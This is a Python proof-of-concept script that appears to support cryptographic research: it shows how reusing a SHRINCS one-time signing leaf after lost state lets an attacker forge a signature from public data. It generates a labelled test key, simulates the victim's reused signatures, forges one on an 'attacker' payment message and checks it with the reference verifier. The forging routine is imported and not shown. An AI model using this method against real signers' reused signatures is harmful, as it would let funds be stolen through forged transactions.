"""state-gauntlet oracle: turn a reused SHRINCS one-time leaf into a forged signature.

Scenario: a signer loses its counter (crash, restored backup, cloned device) and signs
two or more different messages with the same `state_ctr`. This script takes only the
PUBLIC key and those public signatures, forges a signature on a message the signer
never saw, and checks it with the unmodified reference verifier `shrincs_verify`.

The secret key is used only to play the victim. The forger functions below never
receive it.

usage: python3 -I forge.py <path to shrincs-bip checkout> <q signatures on the leaf> [grind seconds]
"""
import hashlib, json, subprocess, sys, time
from pathlib import Path

HERE = Path(__file__).resolve().parent
REF = Path(sys.argv[1]).resolve()
Q = int(sys.argv[2])
BUDGET = float(sys.argv[3]) if len(sys.argv) > 3 else 540.0
PICK = int(sys.argv[4]) if len(sys.argv) > 4 else 1   # candidates for the last victim message (1 = no selection)
sys.path.insert(0, str(HERE))
import shrincs_oracle as O
from shrincs_oracle import parse_stateful, index_vector, forge, forgery_bits
S = O.load(REF)          # reference implementation, imported unmodified

CTX = b""
SEED = hashlib.sha256(b"state-gauntlet TEST KEY, never fund").digest() + hashlib.sha256(b"sg2").digest()[:16]
STRUCTURE = bytes([S.FXMSS_SHAPE_UNBALANCED, 8])     # same shape as bdk-dev's P2MR tests
STATE_CTR = 3                                        # the leaf the victim reuses


def main():
    sk, pub = S.shrincs_keygen(SEED, STRUCTURE)
    # --- victim: signs Q different messages, each time believing STATE_CTR is unused ---
    observed = []
    def victim(k):
        msg = hashlib.sha256(b"state-gauntlet victim sighash %d" % k).digest()
        sig = S.shrincs_sign(msg, CTX, sk, STATE_CTR, None)
        assert S.shrincs_verify(msg, sig, CTX, pub)
        return (msg, sig)
    observed = [victim(k) for k in range(Q - 1)]
    # The last message is the reuse. With PICK > 1 we look at PICK candidate messages and keep the
    # cheapest one to exploit; this is recorded in the report so nobody mistakes it for a typical pair.
    cands = [victim(k) for k in range(Q - 1, Q - 1 + PICK)]
    def bits_with(c):
        ps = [parse_stateful(s_) for _, s_ in observed + [c]]
        return forgery_bits([index_vector(pub, m, p) for (m, _), p in zip(observed + [c], ps)])[0]
    scored = sorted((bits_with(c), i) for i, c in enumerate(cands))
    observed.append(cands[scored[0][1]])
    selection = dict(last_message_candidates=PICK, candidate_bits_min=round(scored[0][0], 2),
                     candidate_bits_median=round(scored[len(scored) // 2][0], 2),
                     candidate_bits_max=round(scored[-1][0], 2))
    del sk
    # --- attacker: public key + observed signatures only ---
    target = hashlib.sha256(b"state-gauntlet ATTACKER sighash: pay everything to attacker").digest()
    assert all(target != m for m, _ in observed)
    t0 = time.time()
    forged, stats = forge(pub, observed, target, BUDGET)
    report = dict(reference_commit=subprocess.run(["git", "-C", str(REF), "rev-parse", "HEAD"],
                                                  capture_output=True, text=True).stdout.strip(),
                  structure=STRUCTURE.hex(), state_ctr=STATE_CTR, signatures_on_leaf=Q,
                  pubkey=pub.hex(), observed=[dict(message=m.hex(), signature=s.hex()) for m, s in observed],
                  target_message=target.hex(), **selection, **stats)
    if forged is not None:
        ok = S.shrincs_verify(target, forged, CTX, pub)
        report.update(forged_signature=forged.hex(), reference_verifier_accepts=ok,
                      forged_differs_from_observed=all(forged != s for _, s in observed))
    out = HERE / ("forgery-q%d%s.json" % (Q, "" if PICK == 1 else "-pick%d" % PICK))
    out.write_text(json.dumps(report, indent=1))
    print(json.dumps({k: v for k, v in report.items() if k not in ("observed", "vectors", "forged_signature")}, indent=1))
    print("wrote", out, "wall", round(time.time() - t0, 1), "s")

main()
